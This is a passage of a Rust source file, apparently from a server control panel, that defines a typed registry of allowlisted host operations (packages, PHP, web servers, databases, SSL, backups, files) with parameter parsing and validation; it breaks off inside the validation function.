//! Closed, strongly typed operation registry for Red Union.
//!
//! Every host mutationâ€”whether executed locally on Master (`local_node`) or
//! remotely on an Agentâ€”must parse into a known `TypedOperation` variant and
//! pass strict parameter validation before reaching `operation-executor`.

mod types;

pub use types::{
    DatabaseEngine, ManagedAppId, RegistryError, ServiceAction, SiteConfigPayload, SiteDomainSpec,
    SiteHotlinkSpec, SiteLimitAccessSpec, SiteMaintenanceSpec, SiteRedirectSpec,
    SiteReverseProxySpec, WebServerEngine,
};

use serde::{Deserialize, Serialize};
use std::path::{Component, Path};

/// Closed catalog of all allowlisted Phase 1 host operations.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", content = "params", rename_all = "snake_case")]
pub enum TypedOperation {
    PackageInstall {
        manifest_id: String,
    },
    PackageRemove {
        manifest_id: String,
    },
    PackageInspect {
        manifest_id: String,
    },
    PhpInstallVersion {
        version: String,
    },
    PhpManageService {
        version: String,
        action: ServiceAction,
    },
    PhpInstallExtension {
        version: String,
        extension: String,
    },
    PhpUpdateConfig {
        version: String,
        settings: Vec<(String, String)>,
    },
    PhpReadLogs {
        version: String,
        lines: u16,
    },
    PhpPoolUpsert {
        pool_name: String,
        version: String,
        user: String,
        group: String,
        listen_socket: String,
        pm_mode: String,
        max_children: u16,
        start_servers: u16,
        min_spare_servers: u16,
        max_spare_servers: u16,
        max_requests: u32,
    },
    PhpPoolDelete {
        version: String,
        pool_name: String,
    },
    WebServerInstall {
        engine: WebServerEngine,
    },
    WebServerTestConfig {
        engine: WebServerEngine,
    },
    WebServerManageService {
        engine: WebServerEngine,
        action: ServiceAction,
    },
    WebServerEnableServerBlock {
        name: String,
    },
    WebServerDisableServerBlock {
        name: String,
    },
    ApacheVhostEnable {
        name: String,
    },
    ApacheVhostDisable {
        name: String,
    },
    ApacheVhostUpsert {
        name: String,
        server_name: String,
        listen_port: u16,
        document_root: String,
        php_fpm_socket: Option<String>,
    },
    ApacheVhostDelete {
        name: String,
    },
    PhpMyAdminConfigure {
        webserver: WebServerEngine,
        php_version: String,
        bind_mode: String,
        domain: Option<String>,
    },
    PhpMyAdminUninstall,
    DatabaseEngineInstall {
        engine: DatabaseEngine,
    },
    DatabaseEngineManageService {
        engine: DatabaseEngine,
        action: ServiceAction,
    },
    DatabaseCreate {
        engine: DatabaseEngine,
        database_name: String,
    },
    DatabaseDrop {
        engine: DatabaseEngine,
        database_name: String,
    },
    DatabaseUserCreate {
        engine: DatabaseEngine,
        username: String,
        host: String,
        password: String,
        database_name: Option<String>,
    },
    DatabaseUserDrop {
        engine: DatabaseEngine,
        username: String,
        host: String,
    },
    WebsiteProvision {
        domain: String,
        site_slug: String,
        webserver: WebServerEngine,
        php_version: Option<String>,
    },
    WebsiteSuspend {
        domain: String,
        site_slug: String,
    },
    WebsiteUnsuspend {
        domain: String,
        site_slug: String,
    },
    WebsiteAliasAdd {
        site_slug: String,
        alias_domain: String,
    },
    WebsiteAliasRemove {
        site_slug: String,
        alias_domain: String,
    },
    WebsiteRemove {
        domain: String,
        site_slug: String,
        webserver: WebServerEngine,
        php_version: Option<String>,
    },
    WebsiteIssueSsl {
        /// Primary domain used as the Certbot lineage name (`--cert-name`).
        domain: String,
        /// SAN domains requested on the certificate (always includes `domain`).
        #[serde(default)]
        domains: Vec<String>,
        email: String,
        webserver: WebServerEngine,
        /// Optional site config applied (with TLS enabled) after issuance succeeds.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        config: Option<Box<SiteConfigPayload>>,
    },
    WebsiteRenewSsl {
        /// Primary domain used as the Certbot lineage name (`--cert-name`).
        domain: String,
        /// SAN domains kept on renewal (always includes `domain`).
        #[serde(default)]
        domains: Vec<String>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        email: Option<String>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        webserver: Option<WebServerEngine>,
        /// Optional site config re-rendered/reloaded after renewal succeeds.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        config: Option<Box<SiteConfigPayload>>,
    },
    WebsiteHealthCheck {
        domain: String,
        site_slug: String,
    },
    BackupCreate {
        site_slug: String,
        retention_days: u16,
    },
    BackupRestore {
        site_slug: String,
        archive_name: String,
    },
    CronUpsert {
        job_slug: String,
        schedule: String,
        site_slug: String,
        command_kind: String,
    },
    CronRemove {
        job_slug: String,
    },
    GitDeploy {
        site_slug: String,
        repo_url: String,
        branch: String,
        run_composer: bool,
    },
    FirewallAllowPort {
        port: u16,
        protocol: String,
    },
    FirewallDenyPort {
        port: u16,
        protocol: String,
    },
    StorageInspect,
    DockerStatus,
    SiteSetQuota {
        site_slug: String,
        disk_mb: u32,
    },
    SiteToggleWaf {
        domain: String,
        enabled: bool,
    },
    BackupOffsiteSync {
        site_slug: String,
        remote_name: String,
    },
    SftpConfigureUser {
        site_slug: String,
        enabled: bool,
    },
    ApplicationConfigWrite {
        app_id: ManagedAppId,
        content: String,
    },
    ApplicationConfigRestore {
        app_id: ManagedAppId,
        backup_name: String,
    },
    ApplicationConfigValidate {
        app_id: ManagedAppId,
    },
    RedisManageService {
        action: ServiceAction,
    },
    RedisSetPersistence {
        rdb_enabled: bool,
        rdb_save_rules: Vec<String>,
        aof_enabled: bool,
        aof_fsync: String,
    },
    DatabaseGrantPrivileges {
        engine: DatabaseEngine,
        database_name: String,
        username: String,
        privileges: Vec<String>,
    },
    DatabaseRevokePrivileges {
        engine: DatabaseEngine,
        database_name: String,
        username: String,
        privileges: Vec<String>,
    },
    DatabaseUserSetPassword {
        engine: DatabaseEngine,
        username: String,
        password: String,
    },
    FileWrite {
        path: String,
        content: String,
        overwrite: bool,
        create_parents: bool,
    },
    FileMkdir {
        path: String,
    },
    FileRename {
        from: String,
        to: String,
    },
    FileCopy {
        from: String,
        to: String,
    },
    FileMove {
        from: String,
        to: String,
    },
    FileDelete {
        path: String,
        recycle: bool,
    },
    FileRestore {
        recycle_id: String,
    },
    FilePurge {
        recycle_id: String,
    },
    FileEmptyRecycle {
        root: Option<String>,
    },
    FileChmod {
        path: String,
        mode: String,
        recursive: bool,
    },
    FileProtect {
        path: String,
        protected: bool,
    },
    FileCompress {
        paths: Vec<String>,
        target: String,
        format: String,
    },
    FileExtract {
        archive: String,
        destination: String,
    },
    FileRemoteDownload {
        url: String,
        directory: String,
        filename: String,
    },
    FileRoots,
    FileList {
        path: Option<String>,
        page: usize,
        per_page: usize,
    },
    FileDirSize {
        path: String,
    },
    FileRead {
        path: String,
    },
    FileDownload {
        path: String,
    },
    FileSearch {
        path: Option<String>,
        query: String,
        mode: String,
        include_subdirs: bool,
        limit: usize,
    },
    FileRecycleList,
    FileUpload {
        directory: String,
        filename: String,
        content_base64: String,
        overwrite: bool,
    },
    WebsiteSyncConfig {
        config: Box<SiteConfigPayload>,
    },
    WebsiteComposerInstall {
        site_slug: String,
        no_dev: bool,
    },
}

impl TypedOperation {
    /// Canonical dot-separated operation name for auditing and job records.
    #[must_use]
    pub const fn operation_name(&self) -> &'static str {
        match self {
            Self::PackageInstall { .. } => "package.install",
            Self::PackageRemove { .. } => "package.remove",
            Self::PackageInspect { .. } => "package.inspect",
            Self::PhpInstallVersion { .. } => "php.install_version",
            Self::PhpManageService { .. } => "php.manage_service",
            Self::PhpInstallExtension { .. } => "php.install_extension",
            Self::PhpUpdateConfig { .. } => "php.update_config",
            Self::PhpReadLogs { .. } => "php.read_logs",
            Self::PhpPoolUpsert { .. } => "php.pool_upsert",
            Self::PhpPoolDelete { .. } => "php.pool_delete",
            Self::WebServerInstall { .. } => "webserver.install",
            Self::WebServerTestConfig { .. } => "webserver.test_config",
            Self::WebServerManageService { .. } => "webserver.manage_service",
            Self::WebServerEnableServerBlock { .. } => "webserver.enable_server_block",
            Self::WebServerDisableServerBlock { .. } => "webserver.disable_server_block",
            Self::ApacheVhostEnable { .. } => "apache.vhost_enable",
            Self::ApacheVhostDisable { .. } => "apache.vhost_disable",
            Self::ApacheVhostUpsert { .. } => "apache.vhost_upsert",
            Self::ApacheVhostDelete { .. } => "apache.vhost_delete",
            Self::PhpMyAdminConfigure { .. } => "phpmyadmin.configure",
            Self::PhpMyAdminUninstall => "phpmyadmin.uninstall",
            Self::DatabaseEngineInstall { .. } => "database.install_engine",
            Self::DatabaseEngineManageService { .. } => "database.manage_service",
            Self::DatabaseCreate { .. } => "database.create",
            Self::DatabaseDrop { .. } => "database.drop",
            Self::DatabaseUserCreate { .. } => "database.user_create",
            Self::DatabaseUserDrop { .. } => "database.user_drop",
            Self::WebsiteProvision { .. } => "website.provision",
            Self::WebsiteSuspend { .. } => "website.suspend",
            Self::WebsiteUnsuspend { .. } => "website.unsuspend",
            Self::WebsiteAliasAdd { .. } => "website.alias_add",
            Self::WebsiteAliasRemove { .. } => "website.alias_remove",
            Self::WebsiteRemove { .. } => "website.remove",
            Self::WebsiteIssueSsl { .. } => "website.issue_ssl",
            Self::WebsiteRenewSsl { .. } => "website.renew_ssl",
            Self::WebsiteHealthCheck { .. } => "website.health_check",
            Self::BackupCreate { .. } => "backup.create",
            Self::BackupRestore { .. } => "backup.restore",
            Self::CronUpsert { .. } => "cron.upsert",
            Self::CronRemove { .. } => "cron.remove",
            Self::GitDeploy { .. } => "git.deploy",
            Self::FirewallAllowPort { .. } => "firewall.allow_port",
            Self::FirewallDenyPort { .. } => "firewall.deny_port",
            Self::StorageInspect => "storage.inspect",
            Self::DockerStatus => "docker.status",
            Self::SiteSetQuota { .. } => "website.set_quota",
            Self::SiteToggleWaf { .. } => "website.toggle_waf",
            Self::BackupOffsiteSync { .. } => "backup.offsite_sync",
            Self::SftpConfigureUser { .. } => "sftp.configure_user",
            Self::ApplicationConfigWrite { .. } => "application.config_write",
            Self::ApplicationConfigRestore { .. } => "application.config_restore",
            Self::ApplicationConfigValidate { .. } => "application.config_validate",
            Self::RedisManageService { .. } => "redis.manage_service",
            Self::RedisSetPersistence { .. } => "redis.set_persistence",
            Self::DatabaseGrantPrivileges { .. } => "database.grant_privileges",
            Self::DatabaseRevokePrivileges { .. } => "database.revoke_privileges",
            Self::DatabaseUserSetPassword { .. } => "database.user_set_password",
            Self::FileWrite { .. } => "file.write",
            Self::FileMkdir { .. } => "file.mkdir",
            Self::FileRename { .. } => "file.rename",
            Self::FileCopy { .. } => "file.copy",
            Self::FileMove { .. } => "file.move",
            Self::FileDelete { .. } => "file.delete",
            Self::FileRestore { .. } => "file.recycle_restore",
            Self::FilePurge { .. } => "file.recycle_purge",
            Self::FileEmptyRecycle { .. } => "file.recycle_empty",
            Self::FileChmod { .. } => "file.chmod",
            Self::FileProtect { .. } => "file.protect",
            Self::FileCompress { .. } => "file.compress",
            Self::FileExtract { .. } => "file.extract",
            Self::FileRemoteDownload { .. } => "file.remote_download",
            Self::FileRoots => "file.roots",
            Self::FileList { .. } => "file.list",
            Self::FileDirSize { .. } => "file.dir_size",
            Self::FileRead { .. } => "file.read",
            Self::FileDownload { .. } => "file.download",
            Self::FileSearch { .. } => "file.search",
            Self::FileRecycleList => "file.recycle_list",
            Self::FileUpload { .. } => "file.upload",
            Self::WebsiteSyncConfig { .. } => "website.sync_config",
            Self::WebsiteComposerInstall { .. } => "website.composer_install",
        }
    }

    /// Serializes only the inner parameter object accepted by `parse_and_validate`,
    /// matching the shape stored in `jobs.parameters_json` for Agent dispatch.
    pub fn params_value(&self) -> Result<serde_json::Value, serde_json::Error> {
        let encoded = serde_json::to_value(self)?;
        Ok(match encoded {
            serde_json::Value::Object(mut map) => {
                map.remove("params").unwrap_or(serde_json::Value::Null)
            }
            other => other,
        })
    }

    /// Parses an operation name + JSON parameter object into a validated `TypedOperation`.
    pub fn parse_and_validate(
        operation: &str,
        params: &serde_json::Value,
    ) -> Result<Self, RegistryError> {
        let parsed: Self =
            match operation {
                "package.install" => Self::PackageInstall {
                    manifest_id: req_str(params, "manifest_id")?,
                },
                "package.remove" => Self::PackageRemove {
                    manifest_id: req_str(params, "manifest_id")?,
                },
                "package.inspect" => Self::PackageInspect {
                    manifest_id: req_str(params, "manifest_id")?,
                },
                "php.install_version" => Self::PhpInstallVersion {
                    version: req_str(params, "version")?,
                },
                "php.manage_service" => Self::PhpManageService {
                    version: req_str(params, "version")?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                },
                "php.install_extension" => Self::PhpInstallExtension {
                    version: req_str(params, "version")?,
                    extension: req_str(params, "extension")?,
                },
                "php.update_config" => {
                    let version = req_str(params, "version")?;
                    let obj = params
                        .get("settings")
                        .and_then(|v| v.as_object())
                        .ok_or_else(|| {
                            RegistryError::InvalidParameters("missing object 'settings'".into())
                        })?;
                    let mut settings = Vec::with_capacity(obj.len());
                    for (k, v) in obj {
                        let val = v
                            .as_str()
                            .map(str::to_string)
                            .unwrap_or_else(|| v.to_string());
                        settings.push((k.clone(), val));
                    }
                    Self::PhpUpdateConfig { version, settings }
                }
                "php.read_logs" => Self::PhpReadLogs {
                    version: req_str(params, "version")?,
                    lines: params.get("lines").and_then(|v| v.as_u64()).unwrap_or(100) as u16,
                },
                "php.pool_upsert" => Self::PhpPoolUpsert {
                    pool_name: req_str(params, "pool_name")?,
                    version: req_str(params, "version")?,
                    user: req_str(params, "user")?,
                    group: req_str(params, "group")?,
                    listen_socket: req_str(params, "listen_socket")?,
                    pm_mode: req_str(params, "pm_mode")?,
                    max_children: params
                        .get("max_children")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(10) as u16,
                    start_servers: params
                        .get("start_servers")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(2) as u16,
                    min_spare_servers: params
                        .get("min_spare_servers")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(1) as u16,
                    max_spare_servers: params
                        .get("max_spare_servers")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(4) as u16,
                    max_requests: params
                        .get("max_requests")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(500) as u32,
                },
                "php.pool_delete" => Self::PhpPoolDelete {
                    version: req_str(params, "version")?,
                    pool_name: req_str(params, "pool_name")?,
                },
                "webserver.install" => Self::WebServerInstall {
                    engine: req_engine(params)?,
                },
                "webserver.test_config" => Self::WebServerTestConfig {
                    engine: req_engine(params)?,
                },
                "webserver.manage_service" => Self::WebServerManageService {
                    engine: req_engine(params)?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                },
                "webserver.enable_server_block" => Self::WebServerEnableServerBlock {
                    name: req_str(params, "name")?,
                },
                "webserver.disable_server_block" => Self::WebServerDisableServerBlock {
                    name: req_str(params, "name")?,
                },
                "apache.vhost_enable" => Self::ApacheVhostEnable {
                    name: req_str(params, "name")?,
                },
                "apache.vhost_disable" => Self::ApacheVhostDisable {
                    name: req_str(params, "name")?,
                },
                "apache.vhost_upsert" => Self::ApacheVhostUpsert {
                    name: req_str(params, "name")?,
                    server_name: req_str(params, "server_name")?,
                    listen_port: params
                        .get("listen_port")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(80) as u16,
                    document_root: req_str(params, "document_root")?,
                    php_fpm_socket: params
                        .get("php_fpm_socket")
                        .and_then(|v| v.as_str())
                        .map(str::to_string),
                },
                "apache.vhost_delete" => Self::ApacheVhostDelete {
                    name: req_str(params, "name")?,
                },
                "phpmyadmin.configure" => Self::PhpMyAdminConfigure {
                    webserver: req_engine(params)?,
                    php_version: req_str(params, "php_version")?,
                    bind_mode: req_str(params, "bind_mode")?,
                    domain: params
                        .get("domain")
                        .and_then(|v| v.as_str())
                        .map(str::to_string),
                },
                "phpmyadmin.uninstall" => Self::PhpMyAdminUninstall,
                "database.install_engine" => Self::DatabaseEngineInstall {
                    engine: req_db_engine(params)?,
                },
                "database.manage_service" => Self::DatabaseEngineManageService {
                    engine: req_db_engine(params)?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                },
                "database.create" => Self::DatabaseCreate {
                    engine: req_db_engine(params)?,
                    database_name: req_str(params, "database_name")?,
                },
                "database.drop" => Self::DatabaseDrop {
                    engine: req_db_engine(params)?,
                    database_name: req_str(params, "database_name")?,
                },
                "database.user_create" => Self::DatabaseUserCreate {
                    engine: req_db_engine(params)?,
                    username: req_str(params, "username")?,
                    host: params
                        .get("host")
                        .and_then(|v| v.as_str())
                        .unwrap_or("localhost")
                        .to_string(),
                    password: req_str(params, "password")?,
                    database_name: params
                        .get("database_name")
                        .and_then(|v| v.as_str())
                        .map(str::to_string),
                },
                "database.user_drop" => Self::DatabaseUserDrop {
                    engine: req_db_engine(params)?,
                    username: req_str(params, "username")?,
                    host: params
                        .get("host")
                        .and_then(|v| v.as_str())
                        .unwrap_or("localhost")
                        .to_string(),
                },
                "website.suspend" => Self::WebsiteSuspend {
                    domain: req_str(params, "domain")?,
                    site_slug: req_str(params, "site_slug")?,
                },
                "website.unsuspend" => Self::WebsiteUnsuspend {
                    domain: req_str(params, "domain")?,
                    site_slug: req_str(params, "site_slug")?,
                },
                "website.alias_add" => Self::WebsiteAliasAdd {
                    site_slug: req_str(params, "site_slug")?,
                    alias_domain: req_str(params, "alias_domain")?,
                },
                "website.alias_remove" => Self::WebsiteAliasRemove {
                    site_slug: req_str(params, "site_slug")?,
                    alias_domain: req_str(params, "alias_domain")?,
                },
                "website.provision" => Self::WebsiteProvision {
                    domain: req_str(params, "domain")?,
                    site_slug: req_str(params, "site_slug")?,
                    webserver: serde_json::from_value(
                        params.get("webserver").cloned().ok_or_else(|| {
                            RegistryError::InvalidParameters("missing field 'webserver'".into())
                        })?,
                    )
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                    php_version: params
                        .get("php_version")
                        .and_then(|v| v.as_str())
                        .filter(|s| !s.is_empty())
                        .map(str::to_string),
                },
                "website.remove" => Self::WebsiteRemove {
                    domain: req_str(params, "domain")?,
                    site_slug: req_str(params, "site_slug")?,
                    webserver: serde_json::from_value(
                        params.get("webserver").cloned().ok_or_else(|| {
                            RegistryError::InvalidParameters("missing field 'webserver'".into())
                        })?,
                    )
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                    php_version: params
                        .get("php_version")
                        .and_then(|v| v.as_str())
                        .filter(|s| !s.is_empty())
                        .map(str::to_string),
                },
                "website.issue_ssl" => {
                    let domain = req_str(params, "domain")?;
                    let domains = parse_cert_domains_field(params, &domain)?;
                    Self::WebsiteIssueSsl {
                        domain,
                        domains,
                        email: req_str(params, "email")?,
                        webserver: serde_json::from_value(
                            params.get("webserver").cloned().ok_or_else(|| {
                                RegistryError::InvalidParameters("missing field 'webserver'".into())
                            })?,
                        )
                        .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                        config: parse_optional_site_config(params)?,
                    }
                }
                "website.renew_ssl" => {
                    let domain = req_str(params, "domain")?;
                    let domains = parse_cert_domains_field(params, &domain)?;
                    Self::WebsiteRenewSsl {
                        domain,
                        domains,
                        email: match params.get("email") {
                            None | Some(serde_json::Value::Null) => None,
                            Some(v) => Some(
                                v.as_str()
                                    .ok_or_else(|| {
                                        RegistryError::InvalidParameters(
                                            "field 'email' must be a string".into(),
                                        )
                                    })?
                                    .to_string(),
                            ),
                        },
                        webserver: match params.get("webserver") {
                            None | Some(serde_json::Value::Null) => None,
                            Some(v) => Some(
                                serde_json::from_value(v.clone())
                                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                            ),
                        },
                        config: parse_optional_site_config(params)?,
                    }
                }
                "website.health_check" => Self::WebsiteHealthCheck {
                    domain: req_str(params, "domain")?,
                    site_slug: req_str(params, "site_slug")?,
                },
                "backup.create" => Self::BackupCreate {
                    site_slug: req_str(params, "site_slug")?,
                    retention_days: params
                        .get("retention_days")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(7) as u16,
                },
                "backup.restore" => Self::BackupRestore {
                    site_slug: req_str(params, "site_slug")?,
                    archive_name: req_str(params, "archive_name")?,
                },
                "cron.upsert" => Self::CronUpsert {
                    job_slug: req_str(params, "job_slug")?,
                    schedule: req_str(params, "schedule")?,
                    site_slug: req_str(params, "site_slug")?,
                    command_kind: req_str(params, "command_kind")?,
                },
                "cron.remove" => Self::CronRemove {
                    job_slug: req_str(params, "job_slug")?,
                },
                "git.deploy" => Self::GitDeploy {
                    site_slug: req_str(params, "site_slug")?,
                    repo_url: req_str(params, "repo_url")?,
                    branch: params
                        .get("branch")
                        .and_then(|v| v.as_str())
                        .unwrap_or("main")
                        .to_string(),
                    run_composer: params
                        .get("run_composer")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false),
                },
                "firewall.allow_port" => {
                    Self::FirewallAllowPort {
                        port: params.get("port").and_then(|v| v.as_u64()).ok_or_else(|| {
                            RegistryError::InvalidParameters("missing port".into())
                        })? as u16,
                        protocol: params
                            .get("protocol")
                            .and_then(|v| v.as_str())
                            .unwrap_or("tcp")
                            .to_string(),
                    }
                }
                "firewall.deny_port" => {
                    Self::FirewallDenyPort {
                        port: params.get("port").and_then(|v| v.as_u64()).ok_or_else(|| {
                            RegistryError::InvalidParameters("missing port".into())
                        })? as u16,
                        protocol: params
                            .get("protocol")
                            .and_then(|v| v.as_str())
                            .unwrap_or("tcp")
                            .to_string(),
                    }
                }
                "storage.inspect" => Self::StorageInspect,
                "docker.status" => Self::DockerStatus,
                "website.set_quota" => {
                    Self::SiteSetQuota {
                        site_slug: req_str(params, "site_slug")?,
                        disk_mb: params.get("disk_mb").and_then(|v| v.as_u64()).ok_or_else(
                            || RegistryError::InvalidParameters("missing disk_mb".into()),
                        )? as u32,
                    }
                }
                "website.toggle_waf" => Self::SiteToggleWaf {
                    domain: req_str(params, "domain")?,
                    enabled: params
                        .get("enabled")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(true),
                },
                "backup.offsite_sync" => Self::BackupOffsiteSync {
                    site_slug: req_str(params, "site_slug")?,
                    remote_name: req_str(params, "remote_name")?,
                },
                "sftp.configure_user" => Self::SftpConfigureUser {
                    site_slug: req_str(params, "site_slug")?,
                    enabled: params
                        .get("enabled")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(true),
                },
                "application.config_write" => Self::ApplicationConfigWrite {
                    app_id: ManagedAppId::parse(&req_str(params, "app_id")?)?,
                    content: req_str(params, "content")?,
                },
                "application.config_restore" => Self::ApplicationConfigRestore {
                    app_id: ManagedAppId::parse(&req_str(params, "app_id")?)?,
                    backup_name: req_str(params, "backup_name")?,
                },
                "application.config_validate" => Self::ApplicationConfigValidate {
                    app_id: ManagedAppId::parse(&req_str(params, "app_id")?)?,
                },
                "redis.manage_service" => Self::RedisManageService {
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing field 'action'".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                },
                "redis.set_persistence" => Self::RedisSetPersistence {
                    rdb_enabled: params
                        .get("rdb_enabled")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(true),
                    rdb_save_rules: params
                        .get("rdb_save_rules")
                        .and_then(|v| v.as_array())
                        .map(|arr| {
                            arr.iter()
                                .filter_map(|x| x.as_str().map(str::to_string))
                                .collect()
                        })
                        .unwrap_or_default(),
                    aof_enabled: params
                        .get("aof_enabled")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false),
                    aof_fsync: params
                        .get("aof_fsync")
                        .and_then(|v| v.as_str())
                        .unwrap_or("everysec")
                        .to_string(),
                },
                "database.grant_privileges" => Self::DatabaseGrantPrivileges {
                    engine: req_db_engine(params)?,
                    database_name: req_str(params, "database_name")?,
                    username: req_str(params, "username")?,
                    privileges: params
                        .get("privileges")
                        .and_then(|v| v.as_array())
                        .map(|arr| {
                            arr.iter()
                                .filter_map(|x| x.as_str().map(|s| s.trim().to_uppercase()))
                                .collect()
                        })
                        .unwrap_or_default(),
                },
                "database.revoke_privileges" => Self::DatabaseRevokePrivileges {
                    engine: req_db_engine(params)?,
                    database_name: req_str(params, "database_name")?,
                    username: req_str(params, "username")?,
                    privileges: params
                        .get("privileges")
                        .and_then(|v| v.as_array())
                        .map(|arr| {
                            arr.iter()
                                .filter_map(|x| x.as_str().map(|s| s.trim().to_uppercase()))
                                .collect()
                        })
                        .unwrap_or_default(),
                },
                "database.user_set_password" => Self::DatabaseUserSetPassword {
                    engine: req_db_engine(params)?,
                    username: req_str(params, "username")?,
                    password: req_str(params, "password")?,
                },
                "file.write" => Self::FileWrite {
                    path: req_str(params, "path")?,
                    content: req_str(params, "content")?,
                    overwrite: params
                        .get("overwrite")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false),
                    create_parents: params
                        .get("create_parents")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false),
                },
                "file.mkdir" => Self::FileMkdir {
                    path: req_str(params, "path")?,
                },
                "file.rename" => Self::FileRename {
                    from: req_str(params, "from")?,
                    to: req_str(params, "to")?,
                },
                "file.copy" => Self::FileCopy {
                    from: req_str(params, "from")?,
                    to: req_str(params, "to")?,
                },
                "file.move" => Self::FileMove {
                    from: req_str(params, "from")?,
                    to: req_str(params, "to")?,
                },
                "file.delete" => Self::FileDelete {
                    path: req_str(params, "path")?,
                    recycle: params
                        .get("recycle")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(true),
                },
                "file.recycle_restore" => Self::FileRestore {
                    recycle_id: req_str(params, "recycle_id")?,
                },
                "file.recycle_purge" => Self::FilePurge {
                    recycle_id: req_str(params, "recycle_id")?,
                },
                "file.recycle_empty" => Self::FileEmptyRecycle {
                    root: params
                        .get("root")
                        .and_then(|v| v.as_str())
                        .filter(|s| !s.is_empty())
                        .map(str::to_string),
                },
                "file.chmod" => Self::FileChmod {
                    path: req_str(params, "path")?,
                    mode: req_str(params, "mode")?,
                    recursive: params
                        .get("recursive")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false),
                },
                "file.protect" => Self::FileProtect {
                    path: req_str(params, "path")?,
                    protected: params
                        .get("protected")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(true),
                },
                "file.compress" => Self::FileCompress {
                    paths: params
                        .get("paths")
                        .and_then(|v| v.as_array())
                        .map(|arr| {
                            arr.iter()
                                .filter_map(|x| x.as_str().map(str::to_string))
                                .collect()
                        })
                        .ok_or_else(|| {
                            RegistryError::InvalidParameters("missing array 'paths'".into())
                        })?,
                    target: req_str(params, "target")?,
                    format: params
                        .get("format")
                        .and_then(|v| v.as_str())
                        .unwrap_or("tar.gz")
                        .to_string(),
                },
                "file.extract" => Self::FileExtract {
                    archive: req_str(params, "archive")?,
                    destination: req_str(params, "destination")?,
                },
                "file.remote_download" => Self::FileRemoteDownload {
                    url: req_str(params, "url")?,
                    directory: req_str(params, "directory")?,
                    filename: req_str(params, "filename")?,
                },
                "file.roots" => Self::FileRoots,
                "file.list" => Self::FileList {
                    path: params
                        .get("path")
                        .and_then(|v| v.as_str())
                        .filter(|s| !s.is_empty())
                        .map(str::to_string),
                    page: params
                        .get("page")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(1)
                        .max(1) as usize,
                    per_page: params
                        .get("per_page")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(100)
                        .clamp(1, 500) as usize,
                },
                "file.dir_size" => Self::FileDirSize {
                    path: req_str(params, "path")?,
                },
                "file.read" => Self::FileRead {
                    path: req_str(params, "path")?,
                },
                "file.download" => Self::FileDownload {
                    path: req_str(params, "path")?,
                },
                "file.search" => Self::FileSearch {
                    path: params
                        .get("path")
                        .and_then(|v| v.as_str())
                        .filter(|s| !s.is_empty())
                        .map(str::to_string),
                    query: req_str(params, "query")?,
                    mode: params
                        .get("mode")
                        .and_then(|v| v.as_str())
                        .unwrap_or("content")
                        .to_string(),
                    include_subdirs: params
                        .get("include_subdirs")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false),
                    limit: params
                        .get("limit")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(100)
                        .clamp(1, 200) as usize,
                },
                "file.recycle_list" => Self::FileRecycleList,
                "file.upload" => Self::FileUpload {
                    directory: req_str(params, "directory")?,
                    filename: req_str(params, "filename")?,
                    content_base64: req_str(params, "content_base64")?,
                    overwrite: params
                        .get("overwrite")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false),
                },
                "website.sync_config" => Self::WebsiteSyncConfig {
                    config: Box::new(
                        serde_json::from_value(params.get("config").cloned().ok_or_else(|| {
                            RegistryError::InvalidParameters("missing object 'config'".into())
                        })?)
                        .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                    ),
                },
                "website.composer_install" => Self::WebsiteComposerInstall {
                    site_slug: req_str(params, "site_slug")?,
                    no_dev: params
                        .get("no_dev")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(true),
                },
                other => return Err(RegistryError::UnknownOperation(other.to_string())),
            };

        parsed.validate()?;
        Ok(parsed)
    }

    /// Enforces strict syntactic and allowlist invariants on all fields.
    pub fn validate(&self) -> Result<(), RegistryError> {
        match self {
            Self::PackageInstall { manifest_id }
            | Self::PackageRemove { manifest_id }
            | Self::PackageInspect { manifest_id } => validate_slug(manifest_id, "manifest_id"),
            Self::PhpInstallVersion { version } | Self::PhpManageService { version, .. } => {
                validate_php_version(version)
            }
            Self::PhpInstallExtension { version, extension } => {
                validate_php_version(version)?;
                validate_slug(extension, "extension")
            }
            Self::PhpUpdateConfig { version, settings } => {
                validate_php_version(version)?;
                if settings.is_empty() {
                    return Err(RegistryError::InvalidParameters(
